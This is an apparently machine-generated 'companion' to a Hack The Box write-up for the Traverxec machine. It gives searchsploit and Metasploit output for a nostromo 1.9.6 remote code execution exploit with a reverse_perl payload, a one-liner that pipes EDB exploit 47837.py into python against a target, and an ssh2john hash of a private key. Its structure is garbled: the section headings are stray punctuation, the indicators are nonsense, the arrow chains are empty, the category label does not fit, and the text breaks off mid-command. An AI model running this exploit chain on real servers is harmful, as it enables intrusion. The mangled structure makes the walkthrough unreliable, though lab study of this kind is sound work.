# Traverxec - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-203D92BCFB2C259B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Traverxec/traverxec-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traverxec/traverxec-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Traverxec - Write-up.

## Concept

Public write-up for Traverxec - Write-up.

## Objective

Reproduce the documented solution for Traverxec - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- .
- :
- 2020-08-06
- We could nearly directly execute it from EDB but we need to remove a line to be able to execute it.

## Tools

nmap, ffuf, wget, python, file, john, git

## Phases

### analysis: .

, → , → , → , → , → → ,

```bash
searchsploit nostromo 1.9.6
--------------------------------------------------------------------------------------------
----------------------------------------
```

**Expected:** Exploit Title
|
Path
...
|
(/usr/share/exploitdb/)
...
--------------------------------------------------------------------------------------------
----------------------------------------
...
nostromo 1.9.6 - Remote Code Execution
|
exploits/multiple/remote/47837.py
...
--------------------------------------------------------------------------------------------
----------------------------------------
...
Shellcodes: No Result

### analysis: :

, → → , → ,

**Expected:** msf5 > search nostromo_code_exec
...
Matching Modules
================
...
# Name
Disclosure Date Rank Check Description
- ----
--------------- ---- ----- -----------
0 exploit/multi/http/nostromo_code_exec 2019-10-20
good Yes
Nostromo Directory
Traversal Remote Command Execution
...
msf5 > use 0
msf5 exploit(multi/http/nostromo_code_exec) > options
...
Module options (exploit/multi/http/nostromo_code_exec):
...
Name
Current Setting Required Description
----
--------------- -------- -----------
Proxies
no
A proxy chain of format
type:host:port[,type:host:port][...]
...
RHOSTS
yes
The target host(s), range CIDR identifier, or hosts
file with syntax 'file:'

### analysis: 2020-08-06

→ , , →

```bash
Id Name
-- ----
0
Automatic (Unix In-Memory)
```

**Expected:** RPORT
80
yes
The target port (TCP)
SRVHOST 0.0.0.0
yes
The local host to listen on. This must be an address on
the local machine or 0.0.0.0
...
SRVPORT 8080
yes
The local port to listen on.
SSL
false
no
Negotiate SSL/TLS for outgoing connections
SSLCert
no
Path to a custom SSL certificate (default is randomly
generated)
...
URIPATH
no
The URI to use for this exploit (default is random)
VHOST
no
HTTP server virtual host
...
Payload options (cmd/unix/reverse_perl):
...
Name
Current Setting Required Description
----
--------------- -------- -----------
LHOST
yes
The listen address (an interface may be specified)
LPORT 4444
yes
The listen port
...
Exploit target:

### analysis: We could nearly directly execute it from EDB but we need to remove a line to be able to execute it.

→ ,

**Expected:** $ sed '10d' /usr/share/exploitdb/exploits/multiple/remote/47837.py | python - {target_ip} 80
id

### analysis: and cracked it:

, →

**Expected:** $ ssh2john home/david/.ssh/id_rsa
/usr/bin/ssh2john:103: DeprecationWarning: decodestring() is a deprecated alias since Python
3.1, use decodebytes()
...
data = base64.decodestring(data)
home/david/.ssh/id_rsa:$sshng$1$16$477EEFFBA56F9D283D349033D5D08C4F$1200$b1ec9e1ff7de1b5f5395468c76f1d92bfdaa7f2f29c3076bf6c83be71e213e9249f186ae856a2b08de0b3c957ec1f086b6e8813df672f993e494b90e9de220828aee2e45465b8938eb9d69c1e9199e3b13f0830cde39dd2cd491923c424d7dd62b35bd5453ee8d24199c733d261a3a27c3bc2d3ce5face868cfa45c63a3602bda73f08e87dd41e8cf05e3bb917c0315444952972c02da4701b5da248f4b1725fc22143c7eb4ce38bb81326b92130873f4a563c369222c12f2292fac513f7f57b1c75475b8ed8fc454582b1172aed0e3fcac5b5850b43eee4ee77dbedf1c880a27fe906197baf6bd005c43adbf8e3321c63538c1abc90a79095ced7021cbc92ffd1ac441d1dd13b65a98d8b5e4fb59ee60fcb26498729e013b6cff63b29fa179c75346a56a4e73fbcc8f06c8a4d5f8a3600349bb51640d4be260aaf490f580e3648c05940f23c493fd1ecb965974f464dea999865cfeb36408497697fa096da241de33ffd465b3a3fab925703a8e3cab77dc590cde5b5f613683375c08f779a8ec70ce76ba8ecda431d0b121135512b9ef486048052d2cfce9d7a479c94e332b92a82b3d609e2c07f4c443d3824b6a8b543620c26a856f4b914b38f2cfb3ef6
...
$ john --wordlist=/usr/share/wordlists/pa

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Traverxec/traverxec-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Traverxec/traverxec-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
